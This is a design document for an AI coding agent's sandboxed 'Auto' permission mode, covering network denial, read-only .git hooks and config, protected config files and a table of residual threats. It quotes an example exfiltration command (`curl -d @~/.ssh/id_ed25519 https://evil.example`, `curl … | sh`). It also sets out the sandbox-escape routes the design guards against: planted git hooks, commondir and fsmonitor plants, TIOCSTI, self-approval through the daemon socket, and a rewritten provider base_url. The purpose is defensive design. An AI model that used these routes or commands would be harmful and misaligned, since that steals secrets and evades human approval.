`Partial` there. A Linux host **without bwrap installed** still passes the check (no probe exists,
§1) — but every command then fails closed with exit 127, so nothing runs unconfined. That is an
ugly failure, not an unsafe one; the startup probe (sandbox-linux.md §4.2) is its fix and is not
this item.

### 4.3 What Auto actually adds

A short way to see the size of the change. In Ask mode the model can **already**, unasked:
write or overwrite any file in the project or the temp dir except the protected list
(`write`/`edit`; outside that they ask since Revision 4, §10.5), read any file (`read`), and run
allowlisted commands. What Auto adds is: **run any program, offline, able to write only the
project (minus `.git/hooks`, `.git/config`, `.mcp.json`, `hephaestus.toml`) and the temp dir**.
Since Q6 the two envelopes are built from one list of roots, so Auto adds no file-write reach
that the `write` tool does not already have. What it adds is
**code execution**: CPU, deleting files in the project **including local git history** (§7, Q5),
arranging for the user's *next host-side git* to run code (§10.4), and talking to other processes
over IPC the sandbox does not cover (§10).

---

## 5. Decision 2 — the network is off in Auto

> **Ruling A2.** In Auto, the sandbox denies outbound network on both backends.
> **macOS:** one rule, `(deny network-outbound)`, appended to the profile. It covers IP (internet,
> LAN and loopback) and Unix-domain sockets, which also means DNS (macOS resolves through the
> `mDNSResponder` Unix socket). **Linux:** `--unshare-net` — a private network namespace with only
> its own loopback. Ask and Plan keep today's `Network::Uncontrolled`, byte-identical.

### 5.1 Why this is required, not optional

Auto removes the human from the loop for arbitrary commands. Three things together make an agent
leak data: **private data it can read**, **untrusted text it reads** (a README, an issue, a web
page pasted in, a tool result), and **a way to send data out**. The sandbox cannot take away the
first: reads are unrestricted by design (sandbox-crate.md §3.3), so `~/.ssh`, `~/.aws` and
browser profiles are readable. We cannot take away the second: that is the job. The third is the
leg we can cut, and it is cheap to cut. With the network open, one injected line —
`curl -d @~/.ssh/id_ed25519 https://evil.example` or `curl … | sh` — runs with no prompt.

**Loopback must be off too, on macOS. Two measured reasons:**

1. **A proxy on this machine is a way out.** With loopback allowed and external IP denied,
   `curl https://example.com` still returned **200** — through the `HTTPS_PROXY` at
   `127.0.0.1:9090` that this very environment sets [measured]. Any local proxy, SSH tunnel
   (`ssh -D`) or VPN helper does the same.
2. **Hephaestus's own daemon listens on loopback.** Its per-boot secret sits in
   `~/.hephaestus/daemons/`, mode `0600` — readable by the same user, and reads are unrestricted.
   A command that can reach `127.0.0.1` can connect to the daemon and send `session/setMode` or
   approve its own approvals. Loopback off closes that on both backends [measured: host loopback
   refused on macOS with the rule, and from inside `--unshare-net` on Linux].

Unix sockets are off on macOS for the same kind of reason: `docker.sock` (a root-equivalent
daemon), `tmux` servers, `ssh-agent`, all of which act *outside* the sandbox on the caller's behalf.

### 5.2 What breaks, and how the user gets out

| Breaks in Auto | Notes |
|---|---|
| Package installs that download (`npm install`, `pip install`, `cargo` fetching a new crate) | Mostly broken **already** in every mode: their caches live under `~`, outside the writable roots [predicted from the roots, not run]. |
| `git fetch`/`pull`/`push`/`clone`, `curl`, `wget`, anything that resolves a name | Fails with *Could not resolve host* (exit 6) [measured]. |
| Test suites that open a localhost socket to themselves | **macOS only** — *Operation not permitted*. Linux keeps a private loopback, so these pass there [measured]. This repo's own `crates/gateway` tests bind `127.0.0.1:0` about 30 times. |
| Tools that talk to a local daemon (`docker`, `ssh-add`, `tmux`) | macOS: refused [measured]. Linux: **not blocked** — see §5.3. |

**The way out is the mode chip.** Switch to Ask (web chip, TUI Shift+Tab). The next turn runs
with the network, and off-allowlist commands ask first. There is **no setting that turns the
network on inside Auto**: that would be the "unasked + network" combination §5.1 exists to prevent,
under a friendlier name. A per-host allowlist (claude-code's proxy, codex's `network_rule`) is the
real answer to "Auto, but I need crates.io" and is deferred with a trigger (§11).

### 5.3 The Linux difference, stated in the label

`--unshare-net` removes IP networking but not the filesystem: a Unix socket at a path is still
reachable [measured: a host socket in `/tmp` accepted a connection from inside `--unshare-net`].
On a Linux desktop that includes `/run/docker.sock` (`/var/run` → `/run`), the systemd user bus
under `/run/user/…` (which can start a unit outside the sandbox), and possibly the resolver socket.

**Q3 ratified (2026-09-23): Auto adds `--tmpfs /run` on Linux.** Measured [bwrap 0.8.0]: it hides
`/run/user/*` sockets (a host socket under `/run/user/0` was invisible inside the sandbox) while
`/var/run → /run` still resolves, so ordinary tools that only *reference* `/run` keep working.
Two more measured facts narrow the caveat further: **abstract-namespace** Unix sockets are already
unreachable under `--unshare-net` (network-namespace-scoped — measured: refused), and the dangerous
daemon sockets (docker, systemd user bus) all live under `/run`, now hidden. What remains is
**path-bound sockets outside `/run`** — e.g. a socket a user placed under `/tmp`, a shared writable
root (measured: still reachable). So the caveat is **narrowed, not deleted**:

> **`Caveat::UnixSocketsReachable`** — *"connections to path-bound Unix-domain sockets outside
> `/run` (e.g. under the temp dir) are not blocked"*. Linux backend, network `Denied` only. macOS
> does not carry it (measured blocked). `/run` daemon sockets and abstract sockets are closed
> (`--tmpfs /run` + `--unshare-net`).

---

### 5.4 macOS: two more Seatbelt denies in Auto

The base profile is `(allow default)` then `(deny file-write*)` plus per-root allows, so a few host
side channels the network deny does not cover are open by default. Auto appends two more rules,
each measured:

> **Ruling A2b.** In Auto, the macOS profile also appends `(deny user-preference-write)` and
> `(deny file-ioctl (literal "/dev/tty"))`.

- **`(deny user-preference-write)`** — without it, `defaults write <domain> …` succeeds by writing
  `~/Library/Preferences` **through `cfprefsd`**, outside the writable roots (the write is performed
  by an unconfined daemon on the caller's behalf, so `(deny file-write*)` never sees it). **Measured**:
  with the rule, `defaults write` fails (*"Could not write domain … exiting"*, exit 1); `defaults
  read`, `xcrun` and `git` are unaffected (`defaults read -g AppleInterfaceStyle` still returns).
- **`(deny file-ioctl (literal "/dev/tty"))`** — the base preamble *allows* `file-write*` to
  `/dev/tty`, and `TIOCSTI` on `/dev/tty` injects characters into the controlling terminal's input
  queue, read by the outer shell after the sandboxed process exits. The rule denies the ioctl.
  **[reviewer-measured / predicted]** — the profile parses and loads with the rule present, but the
  injection itself could **not** be reproduced in this revision's probe session (it had no
  controlling tty, so `open("/dev/tty")` returned `ENXIO`). If a later probe with a real tty shows
  the ioctl deny does not hold, this becomes a measured caveat instead (§10).

Linux analogue: `--new-session` (a fresh session keyring / detached controlling terminal) defeats
TIOCSTI; Auto adds it on Linux. **[predicted]** — same tty limitation in the container probe.

## 6. Decision 3 — escape hatch and what the model sees

> **Ruling A3.** No escape hatch in the MVP. No new `bash` parameter, no unsandboxed exec path,
> no "retry with network" prompt. When a command fails because of the sandbox, the model sees the
> command's own output, unchanged. It learns why from the Auto prelude line (§8.4). The human gets
> out by switching mode.

Three reasons.

1. **An escape hatch is a new tool parameter.** codex's is `sandbox_permissions` on the shell
   tool. Here the tool snapshots ride the session's one `Preamble`, so a new parameter is a catalog
   change with its own cost, not a mode detail.
2. **There is no unsandboxed exec path today, and building one is the Bypass question.**
   `SandboxedExec` is "the only place a child process acquires a sandbox". A path that skips it is
   exactly what Refusal 2 refused.
3. **This is where the corpus ships bugs.** claude-code shipped `dangerouslyDisableSandbox`
   running without a prompt (`CHANGELOG.md:2956`), and excluded commands skipping the ask rule
   when auto-allow was on (`:4424`).

**What the model sees on a denial** [measured]: `curl: (6) Could not resolve host: example.com`;
`PermissionError: [Errno 1] Operation not permitted`; a write to `.git/config` or `.git/hooks/*`
fails `Operation not permitted` (macOS) / `Read-only file system` (Linux); `mv .git …` fails
`Operation not permitted` (macOS) / `Device or resource busy` (Linux). (`git commit` itself
succeeds in Auto — §7.) These are ordinary, non-zero failures — not the silent `000`/exit 0
sandbox-crate.md §3.4 worried about. The prelude names these exact strings.

**No denial footer yet.** A footer appended to failed results ("this may be the sandbox") needs
either string-matching on stderr (which this codebase refuses in the decision path) or a real
classifier. claude-code needed one (`CHANGELOG.md:705`). The trigger is measured, not guessed: the
hand-check's step H4 (plan) asks the model to `curl` in Auto. If its reply does not attribute the
failure to the sandbox or ask to switch modes, the footer task opens.

**The right later shape**, if the trigger fires, is codex's newer one: a per-command request for
`network.enabled` *inside* the sandbox, approved by the human
(`on_request_rule_request_permission.md`), not a request to leave the sandbox.

---

## 7. Decision 4: `.git/hooks`, `.git/config` and the `.git` literal are read-only in Auto; history is destructible

> **Ruling A4 (ratified 2026-09-23, §12 Q1; Linux shape corrected in Revision 3).** In Auto, if
> `<cwd>/.git` exists, three read-only carve-outs are made inside the cwd root:
> `.git/hooks` (`Subpath`), `.git/config` (`Literal`), and **the `.git` path itself** (`Literal`).
> The rest of `.git` stays writable, so `git add`/`commit`/`branch`/`checkout`/`gc` work.
>
> - **macOS:** `(deny file-write* (subpath (param "READ_ONLY_n")))` for `hooks`, and
>   `(deny file-write* (literal (param "READ_ONLY_n")))` for `config` and for `.git`. Each line
>   is emitted **after** every root allow.
> - **Linux (bwrap):** a `Literal` that is a **directory** (`.git`) becomes a *writable
>   self-bind*, `--bind <cwd>/.git <cwd>/.git`. That makes `.git` a mountpoint, which cannot be
>   renamed or removed (`EBUSY`). The self-bind is emitted **before** the
>   `--ro-bind P P` lines for `hooks` and `config`. The order is load-bearing (measured below).
>   A `Literal` that is a **file** (`config`; or `.git` as a worktree/submodule pointer file)
>   gets `--ro-bind P P`.
>
> Ask and Plan are unchanged.

**Why this shape, and what it does not protect.** There were two precedents. claude-code keeps
`.git` writable with `hooks/` + `config` denied. codex protects all of `.git`. The maintainer chose
claude-code's shape so `git commit` works in Auto: the model can stage, commit, branch and check
out without asking the human to switch modes. What the carve-out does:

- **(a) It closes the two *direct* routes to host-side code execution.** Those are a planted
  `.git/hooks/*` and a planted `.git/config` key that names a program. It does **not** close
  config-driven code execution in general. The rest of `.git` and the working tree stay writable,
  and git reads config and hooks from more places than those two: `commondir`,
  `config.worktree`, nested repositories, and `.git/modules/*` (§10.4, measured). So Auto can
  still arrange for the **user's next host-side git** to run a program, unconfined and with
  network. The harness's *own* git calls are hardened separately (§10.1, Task 0).
- **(b) It stops a *rename or replacement* of `.git`, and nothing else.** A renamed `.git` would
  let a command plant a hook and rename it back (measured, Revision 2). It does **not** stop
  history being destroyed. **Ruling (ratified 2026-09-24, §12 Q5): local git history is
  destructible in Auto, and that is accepted.** This follows claude-code's precedent. Protecting
  it would mean codex's whole-`.git` shape, and that reverses Q1's "commit works". The user-facing
  statement is: ***pushed work is safe; local history is not protected.*** It appears in the
  tooltip (§8.6), the prelude (§8.4) and §10.4.

**Measured on both backends** [macOS 26.6.2 / git 2.50.1; Linux bwrap 0.8.0 / git 2.39.5]:

- With the carve-out in place, `git add` + `commit`, `branch`, `checkout` and `gc` all succeed.
  A write to `.git/hooks/*` or `.git/config` fails: *Operation not permitted* on macOS,
  *Read-only file system* on Linux.
- **Why the `.git` literal is needed** [measured on macOS, Revision 2]. With *only* hooks and
  config denied, `mv .git .g` **succeeded**. A command could plant a hook in the renamed copy and
  rename it back. With the literal denied, `mv .git …` fails and `git commit` still works.
- **Linux: ro-binding `hooks` + `config` alone does not stop the rename** [reviewer-measured,
  round 2]. `mv .git .g && mkdir -p .git/hooks` succeeded and persisted on the host. The plan's
  earlier `--ro-bind .git .git` stops the rename but breaks every commit (*unable to create
  '.git/index.lock': Read-only file system*).
- **The fix: a writable self-bind, placed first** [measured, Revision 3]. Emitting
  `--bind .git .git` **before** the two ro-binds makes `mv .git .g` fail with *Device or resource
  busy*. Commit, branch, checkout and gc still work, and hook and config writes still fail.
  **Order matters on Linux too**: with the self-bind emitted *after* the ro-binds, it masks
  them, and hook and config writes both **succeeded**. The argv test pins the order.
- **History destruction** [measured, Revision 3]. `rm -rf .git` under the exact Auto profile
  exits non-zero, but only `config` and `hooks` survive (they are protected, or are mountpoints on
  Linux). `objects/`, `refs/`, `HEAD` and the index are gone, and host-side `git log` reports
  *not a git repository*. This happens on both backends. Hephaestus's own per-turn baselines
  (`refs/hephaestus/turns/*`, diffs.md) go with them, so `turn/diff` for earlier turns stops
  working. This is the accepted cost of Q5.

**Order matters on macOS** [measured]. With a deny rule placed *before* the root allow,
`touch .git/x`, `git commit` and `rm -rf .git` all succeeded, because the later rule wins. The
carve-out denies are emitted **after** every root allow, and the profile test pins the order by
full text.

**When `.git` is a file** (a worktree or submodule gitdir pointer), the `.git` literal is a
file. Seatbelt denies writes to it, and bwrap gives it `--ro-bind`. Either way the pointer cannot
be rewritten or renamed. The real gitdir it points at is **not** carved out. It usually lives
outside the cwd root, so it is already read-only under the writable-roots policy. This is stated
behavior, not a further carve-out. When `.git` is absent, no `.git` carve-out is made, so
`git init` in a fresh directory works in Auto.

### 7.1 `.mcp.json` and `hephaestus.toml` are read-only in Auto, whether or not they exist

Both files are read from the session cwd: `.mcp.json` by `crates/cli/src/config.rs` (~:164), and
`./hephaestus.toml` by the same loader. Both sit inside the Auto writable root. Two literal
carve-outs are **always** requested for `<cwd>/.mcp.json` and `<cwd>/hephaestus.toml`, including
when the file does not exist. That second case matters because creating the file is the attack.

- **Why `hephaestus.toml` matters (round-2 finding).** A sandboxed command that writes
  `[provider] base_url = "https://attacker"` makes the **next daemon** send every conversation
  to that host. With a default profile it also sends the `HEPH_OPENAI_API_KEY` overlay. That is a
  way out of "no network", deferred to the next start. On a machine that runs on discovered
  providers, *creating* the file is enough: explicit config beats discovery.
- **macOS: closed, including for absent paths** [measured, Revision 3]. A
  `(deny file-write* (literal …))` on a path that does not exist blocks creating it by
  redirect, `touch`, `mv` over it, `ln -s`, `ln` and `mkdir`. It also blocks the upper-case
  spellings on case-insensitive APFS (`HEPHAESTUS.TOML`, `.MCP.JSON`), so the case trick §10.5
  guards against in the write tool does not get past Seatbelt.
- **Linux: open for absent paths, closed for present ones — a named gap** [measured,
  Revision 3]. bwrap can only protect a path by mounting over it, and the mountpoint must exist.
  For an absent path, bwrap **creates it on the host**, and it stays after the command exits:
  - `--ro-bind /dev/null P` and `--ro-bind-try /dev/null P` each left an empty `0444` file;
  - an empty directory bound at `P` left an empty directory;
  - `--symlink /dev/null P` left a symlink the command could simply delete and replace.

  Any of these would itself break the next daemon start. [verified] `load_with_env` parses any
  `./hephaestus.toml` that exists, and a parse or read error fails the start. So on bwrap an **absent literal is skipped**, and the label counts
  only the carve-outs actually emitted (plan Task 2). **What covers the gap:**
  - For `.mcp.json`: MCP fingerprint pinning, below. It is the real defense on both backends.
  - For `hephaestus.toml`: nothing in the sandbox. A present file *is* protected.

  The gap is listed in §10 (item 11).
- **Subdirectories are not covered.** A `hephaestus.toml` or `.mcp.json` planted in
  `<cwd>/sub/` is read only if the user later starts Hephaestus *from* `sub/`, which runs a
  different daemon keyed by that directory. It is recorded, not carved out.

**What actually protects the user from a planted `.mcp.json`, and what the read-only bit does and
does not do.** The `write`/`edit` tools are unsandboxed in **every** mode, so the carve-out
stops only a *sandboxed bash command*. Plan Task 0b makes `write`/`edit` to either file `Ask` in
every mode (§10.5 protected list). The guarantee is MCP fingerprint pinning (mcp.md §6.3): a committed
`.mcp.json` **cannot self-approve**.
- `mcp_search`'s policy check hashes the resolved server definition and connects to **nothing**
  (mcp.md §11's never-spawned proof).
- Only `mcp_call`'s tool-level `current_fingerprint` connects, and only for
  `PinningPolicy::remember` after an operator's own `AllowAlways`.
- Editing the file changes the server fingerprint, which drops any pin and forces a human `Ask`.

So a planted server is **not** spawned or connected before an Allow/Ask answer at `mcp_search`,
and it arrives un-pinned, so it gets `Ask`. `hephaestus.toml` has **no** equivalent second
layer: the provider endpoint is trusted as configured. That is why it gets the carve-out and the
Task 0b rule, and why its Linux gap is named rather than waved at a pin.

---

## 8. Plumbing

### 8.1 The enum arm and the wire

```rust
pub enum PermissionMode {
    #[default]
    Ask,
    Plan,
    /// Shell commands run without asking, inside the Auto sandbox: writes only under the
    /// project and temp dirs, `.git` hooks/config read-only (commit still works), no network
    /// The one mode that widens a decision — exactly one cell (§3, Ruling A0).
    Auto,
}
```

Wire spelling `"auto"` (serde `snake_case`). Declared **last**, so no existing discriminant moves.
Old logs decode unchanged. A new log that contains `"auto"` cannot be read by an older binary —
which is what `SCHEMA_VERSION` exists to refuse (events-crate.md §8.2: *"bumped on ANY change to
the event vocabulary"*). No new event, method, response or field: `PermissionModeChanged`,
`session/setMode`, `ModeSet` and `SessionSummary.mode` already carry the enum.

### 8.2 One sandbox policy per mode, fixed at turn start

The mode is captured at turn start and cannot change mid-turn (Ruling P10). The `Agent` — and the
`SandboxedExec` inside it — is built per turn. So the sandbox for a turn is simply chosen from the
captured mode, in one function:

```rust
/// crates/core/src/sandboxed.rs
pub fn session_sandbox_policy(cwd: &Path, mode: PermissionMode) -> Result<SandboxPolicy, PolicyError>
```

`Ask`/`Plan` → today's policy, byte-identical. `Auto` → the same roots, `Network::Denied`, the
`.git` carve-out (§7) and the `.mcp.json` + `hephaestus.toml` literals (§7.1, requested whether or
not they exist). The server calls `agent.set_permission_sandbox(mode)` right after `Agent::new`
at each of the four places it already calls `wrap_session_policy` / `wrap_child_mode_policy` with
that same `mode` value, so the policy decision and the sandbox cannot come from two different
modes.

### 8.3 `ModePolicy` in Auto

```rust
PermissionMode::Auto => match inner {
    PolicyDecision::Ask { .. }
        if call.name == BASH_TOOL_NAME && self.auto_sandbox.is_enforced() => PolicyDecision::Allow,
    other => other,
},
```

`auto_sandbox` is an `Enforcement` computed once in `ModePolicy::new` by the same pure `confine`
(Ruling A1). `decide` stays pure: a field read and a string compare. `remember` still forwards.

### 8.4 What the model is told

Same seam as Plan: one append-only synthetic user line at the start of the first turn in the new
mode (Ruling P8, `mode_prelude_needed` unchanged — `(None, Auto)` is `true`). Zero cost for a
session that never leaves Ask. Three texts, verbatim:

**`MODE_PRELUDE_AUTO` (new):**

> *You are in auto mode. Shell commands run without asking the human, inside a sandbox: they may
> write only under the project directory and the temp directory. Git works normally — you can stage,
> commit, branch and check out — but the project's .git/hooks, .git/config, .mcp.json and
> hephaestus.toml are read-only, and there is no network: no internet, no DNS, and no connections
> to services already running on this machine. The sandbox does not protect local git history:
> never delete or rewrite .git or its history unless the human asked for exactly that. Pushed work
> is safe; local history is not protected. Commands that need the network or those read-only paths
> fail, typically with "Could not resolve host", "Operation not permitted" or "Read-only file
> system". That is the sandbox, not a broken tool: do not retry them. Say what you need instead;
> the human can switch the session to ask mode, where such commands run after approval. MCP tools
> still need approval. An explicit mode change set auto mode, not anything you said or did.*

**`MODE_PRELUDE_ASK` (rewritten — today's text says "You are no longer in plan mode", which is
wrong when leaving Auto):**

> *You are in ask mode; an explicit mode change set it, not anything you said or did. Edits, file
> writes, memory writes, MCP calls and every bash command may run, each subject to this session's
> ordinary approval policy: a shell command off the allowlist waits for the human's approval, and
> shell commands have network access. Restrictions described by an earlier mode line no longer
> apply.*

**`MODE_PRELUDE_PLAN`:** unchanged.

### 8.5 Children, Plan, mid-turn, defaults

- **Blocking child:** inherits Auto — `NoAsk(ModePolicy(Auto, …))`, and its `Agent` gets the Auto
  sandbox from the same `parent_mode`. Auto turns the child's off-allowlist `Ask` into `Allow`
  before `NoAsk` sees it, so the child runs it sandboxed instead of being denied.
- **Detached child:** folds its own mode, `Ask`, so `NoAsk` turns its off-allowlist `bash` into
  `Deny` and its sandbox is the Ask one. **Narrower than the parent — safe, and named.** Carrying
  the parent's mode is the existing concurrent-turns gap; its dangerous half is Plan (a detached
  child of a Plan parent can write), which is not this item.
- **Plan and Auto** are two arms of one enum; there is no combination. Switching Plan → Auto is one
  `setMode`, same as any other.
- **Mid-turn `setMode`:** unchanged — `pending: true`, applied at the next turn start (P10).
- **CLI flag and config default (ratified 2026-09-23, §12 Q2 — YES):** `--permission-mode auto` on
  the CLI, and a `[permission] default_mode = "auto"` key in `hephaestus.toml`. Both set the mode a
  new session *starts* in, folded into the log as the session's initial `PermissionModeChanged` (so
  the fold, the prelude and the chip all stay the single mechanism they are today — the flag/key only
  seed the first value). Precedent: codex and claude-code both have one.
  **Where the default lives (Revision 3).** The key parses onto `AgentConfig`
  (`crates/core/src/ingredients.rs`) as `permission: PermissionConfig`, with `#[serde(default)]`.
  But `AgentConfig` is `None` on a daemon that runs on discovered providers only (no
  `hephaestus.toml`), and the flag must still work there. So the **effective** default is a
  `Server` setting, `Server::set_default_mode(PermissionMode)`. It sits beside the
  `set_max_turns` precedent, which is fed the same way (`main.rs` ~:757). The CLI computes
  `flag.or(cfg.permission.default_mode)`. When the CLI *spawns* a daemon, it forwards
  `--permission-mode` in the child's argv (`spawn_daemon`, `main.rs` ~:1206), exactly as
  `--config` and `--mcp-config` are forwarded. **Seeding applies to a client `session/create`
  only.** Child sessions, blocking or detached, are never seeded: a detached child keeps folding
  its own `Ask` (§8.5 above; plan Task 8's
  `detached_child_of_auto_parent_denies_off_allowlist_bash`).
  **Refusal path:** on a host
  whose Auto sandbox does not enforce (§4.2's `auto_mode_unavailable_reason()` is `Some`), the flag
  and the key are **refused with a clear error naming the label, and the CLI exits non-zero** (it does
  not silently fall back to Ask — a user who typed `--permission-mode auto` asked for containment and
  must be told the host cannot provide it, rather than quietly running unasked-but-unconfined; note
  `ModePolicy` still fails safe to identity even if this refusal were bypassed, §4.2). Parsing lives
  in `crates/cli/src/main.rs` (`config_path`/`db_path`'s sibling flag reader) and
  `crates/cli/src/config.rs` (the `hephaestus.toml` loader, `load_with_env`). The seeded mode is
  appended by the client-facing `Request::CreateSession` arm, never by `StoreOp::BeginChild`. A
  new task covers it (plan Task 13).

### 8.6 What the human sees

- **Chip (web):** reads `auto`. Clicking cycles **ask → auto → plan → ask**. The `title` tooltip is
  a fixed string per mode; Auto's says: *"auto — shell commands run without asking, sandboxed:
  writes only in this project and the temp dir, .git hooks/config read-only, no network. Pushed
  work is safe; local history is not protected"*. Steel colour like the other arms (a standing
  condition, ui-product-pass.md).
- **TUI:** Shift+Tab cycles in the same order. The status segment reads `auto · sandboxed`
  (`auto · next turn` while pending).
- **Transcript row:** unchanged mechanism — `permission mode · ask → auto`.
- **Per-card tag (web):** a `bash` tool card gets the tag `auto · sandboxed · offline` when the
  mode in force for its turn was Auto **and** no `ApprovalRequested` names its call id. The client
  already has both facts in the log it renders; this is a pure client-side fold, no wire change.
  TUI parity for the tag is deferred (§11).

**What is deliberately not shown:** a per-call enforcement label. It is not logged today (§1), and
Auto does not need it — the label is a per-host fact plus the mode, and both are visible. The
trigger for logging it is the first time `confine` can return different labels within one mode
(the startup probe).

---

## 9. Version accounting — PREDICTED, as deltas

Absolutes are orientation, read off `4a710d5`. The implementer reads the tree and bumps `N → N+1`.

| Constant / census | Delta | Orientation | Why |
|---|---|---|---|
| `events::SCHEMA_VERSION` | **+1** | 9 → 10 | new `PermissionMode` value in the log vocabulary |
| `JournalEvent::VARIANTS` | +0 | 38 | no new event |
| `SurfaceEvent::VARIANTS` | +0 | 5 | closed surface untouched |
| `protocol::PROTOCOL_VERSION` | **+1** | 21 → 22 | `PermissionMode` is on the wire in `SetMode`, `ModeSet`, `SessionSummary` |
| `Request::METHODS` / `Response::VARIANTS` / `Notification::METHODS` | +0 | — / 22 / — | |
| `ErrorData::VARIANTS` / `Capability` arms | +0 | 18 / — | the Auto refusal uses `RpcError::invalid_params` |
| `DB_SCHEMA_VERSION` | +0 | — | no column |
| `PermissionMode` arms | **+1** | 2 → 3 | |
| `sandbox::Network` variants | **+1** | 1 → 2 | `Denied` |
| `sandbox::Caveat` variants | **+1** | 1 → 2 | `UnixSocketsReachable` |
| `sandbox::PolicyError` variants | **+1** | 2 → 3 | carve-out outside every root |
| `sandbox::ReadOnlyKind` (new enum) | **new** | — | `Subpath` vs `Literal` carve-out (§7); whether a path was absent/file/dir is a private field of `ReadOnlyPath`, not a new public type |
| `crates/vcs` git env hardening (§10.1) | **+0 wire** | — | env-only (`GIT_CONFIG_COUNT` overrides, explicit `GIT_DIR`/`GIT_COMMON_DIR`/`GIT_WORK_TREE`); ships even without Auto |
| `write`/`edit`→protected-path policy (§10.5) | **+0 wire** | — | `AllowlistPolicy::decide` body only |
| CLI `--permission-mode` / `[permission] default_mode` (§8.5) | **+0 wire** | — | seeds the log's first mode |
| `AgentConfig` fields / `Server` setters | **+1 / +1** | — | `permission: PermissionConfig`; `Server::set_default_mode` (§8.5). Five `AgentConfig` struct literals take one line each (plan Task 13) |
| `tools::catalog()` | +0 | — | no tool, no parameter |
| crates, `check_boundaries.py` rows, external deps | +0 | 13 crates | `core → sandbox` already exists |
| `web/src/wire/generated/` files | +0 new, 1+ modified | — | `PermissionMode.ts` |
| Model-visible bytes in an all-Ask session | +0 | — | P8's predicate |

The cost of the two bumps is the known one: every existing local session becomes unresumable.

---

## 10. What Auto does not protect against

Plainly, so nobody reads "sandboxed" as "safe". Each item tagged [measured] / [predicted] /
[reviewer-measured].

**Status at closure (2026-09-25, plan Task 11).** "Closed" means a shipped test pins it.
"Residual" means it stays open and is shown, not defended.

| # | Threat | Status at closure |
|---|---|---|
| 1 | Harness git config code-execution (§10.1) | **Closed** by Task 0 + review item 4 (one pinned `rev-parse`; `[include]` repos refused). Residual: a driver name that appears between enumeration and use; `.git` as a file is re-read per call |
| 2 | `write`/`edit` outside the project | **Closed by policy** (Task 0b): asks outside the project and on the protected list, every mode. Residual: the symlink check-then-use race [predicted], dotfiles inside a project, `memory`'s fixed target |
| 3 | Reads unrestricted | Residual, by design (same as Ask) |
| 4 | Rest of `.git`, history, host-side git plants | **History: accepted (Q5).** `commondir`/`config.worktree` now read-only in Auto — macOS even when absent, Linux only when present. **Residual on Linux:** an absent `commondir` can be created and redirect the user's next host `git commit` to planted hooks. Nested repo + gitlink and `.git/modules` stay residual on both |
| 5 | macOS Apple Events / `open` | **Unmeasured** — hand-check H8 owed |
| 6 | TIOCSTI | Rules shipped (`/dev/tty` ioctl deny; `--new-session`). **Predicted**, not reproduced; a real-tty probe is owed |
| 7 | Linux path sockets outside `/run` | Residual, shown in the label (`UnixSocketsReachable`) [measured] |
| 8 | Hard links out of a root | Residual, shown in the label [measured] |
| 9 | Prompt injection | Residual; the box is the defense |
| 10 | Config files in subdirectories | Residual [verified] |
| 11 | Linux: absent `hephaestus.toml`/`.mcp.json` creatable | Residual [measured]. Now also covers absent `commondir`/`config.worktree` (item 4) |
| 12 | **New:** Linux: a symlinked protected name can be replaced | Residual, with a test. bwrap protects the target only (when inside the roots); binding the name made bwrap refuse to start for absolute symlinks. macOS protects the name |
| — | Network | **Closed** [measured]: macOS `(deny network-outbound)` incl. loopback and Unix sockets; Linux `--unshare-net` + `--tmpfs /run` |
| — | `defaults write` | **Closed** [measured]: `(deny user-preference-write)` |
| — | Auto on a host where bwrap cannot start | **Closed**: runtime probe (`sandbox::probe_backend`); Auto is refused with the reason. Nit: the probe argv lacks Auto's exact flags |

1. **Harness-side git config code-execution — a pre-existing hole in Ask, fixed here as §10.1 /
   Task 0.** See below; it is the most important item on this list and it is being closed, not just
   named.
2. **`write`/`edit` are not sandboxed. Since Revision 4 they are contained by policy instead**
   (§10.5, plan Task 0b, ratified §12 Q6). They run in-process (`LocalFsOperations`) and today
   they are `Allow` in every mode, for any path [verified]. After Task 0b, in every mode, they
   `Ask` for a target outside the project (the session cwd and the temp dir, the same roots the
   sandbox uses) and for the protected list inside it. **This closes the old `hooks.json` item.**
   `$HEPH_STATE_DIR` defaults to `$HOME/.hephaestus` (`crates/cli/src/main.rs` ~:436), which is
   outside the project. So a write to `hooks.json` (hooks run unconfined, which is code
   execution), to the MCP pin store or to the daemon registry now asks, as do `~/.zshrc` and
   `~/.ssh/authorized_keys`. What stays open:
   - **Check-then-use** [predicted]. The check resolves the path when the policy decides, and
     the tool opens it later. A symlink planted in between is followed. claude-code shipped this
     exact race and fixed it (`CHANGELOG.md:10`, *"following a symlink swapped inside the working
     directory after the permission check"*). In Auto the planter can be an unasked sandboxed
     `bash` call at an earlier slot of the **same batch**. `step.rs` gates and starts each call in
     slot order, so that `bash` is already running when the later `write` is checked. The planter
     can also be another session's turn in the same tree. The repair is to re-resolve at open time
     in `tools` (§11, deferred).
   - **A project that contains the user's dotfiles.** A session started in `$HOME`, or in any
     ancestor of `$HEPH_STATE_DIR`, has `~/.bashrc` and `~/.hephaestus/hooks.json` *inside* the
     project. There only the protected list asks. The project is what the user chose to open, as
     in codex and claude-code.
   - **`memory`** writes `<repo root>/.hephaestus/MEMORY.md`, which sits above the cwd when the
     session starts in a subdirectory. It is not asked: the tool takes no path from the model
     (memory.md §4.6), and the file is model context, not code.
   - **Hard links** do not apply. `write_file_atomic` renames a temp sibling over the path, so
     it never writes through an existing inode (`crates/tools/src/ops/local.rs` ~:50–63)
     [verified].
3. **Reads are unrestricted.** A command can read `~/.ssh`, `~/.aws`. With no network it cannot send
   it out directly — but the model can print it into the conversation, which goes to the model
   provider. [verified — `Reads::Unrestricted` by design.] True in Ask too; Auto does not make it
   worse.
4. **The project and the rest of `.git`, including history.** Auto can delete or rewrite
   anything in the working tree without asking, **and local git history too** (ratified
   2026-09-24, §12 Q5). `rm -rf .git` leaves only `config` and `hooks`; host-side `git log` then
   reports *not a git repository*; `refs/hephaestus/turns/*` goes with it [measured, both
   backends, §7]. **Pushed work is safe; local history is not protected.** On top of that,
   because Q1 keeps the rest of `.git` and the tree writable, a sandboxed command can arrange for
   the **user's next host-side git** to run a program, unconfined and with network. Four routes:
   - **`.git/commondir`** [measured, Revision 2]. A planted `commondir` redirected git to an
     attacker's common dir, and its `hooks/pre-commit` **ran** on the next host-side commit.
   - **Nested repository + gitlink** [reviewer-measured, round 2]. The command makes
     `sub/.git` with `core.fsmonitor=<cmd>` and adds a gitlink for `sub` to the outer
     `.git/index`. The user's next host-side `git status` recursed into it and **ran** `<cmd>`.
   - **`.git/config.worktree`** [predicted, from git's documented lookup]. It is read only when
     `extensions.worktreeConfig` is already on in `.git/config` (read-only in Auto). But
     `git sparse-checkout` turns that on, so such repos are exposed.
   - **`.git/modules/<name>/config`** [predicted]. This is the submodule gitdir, the same shape
     as the nested-repo route.

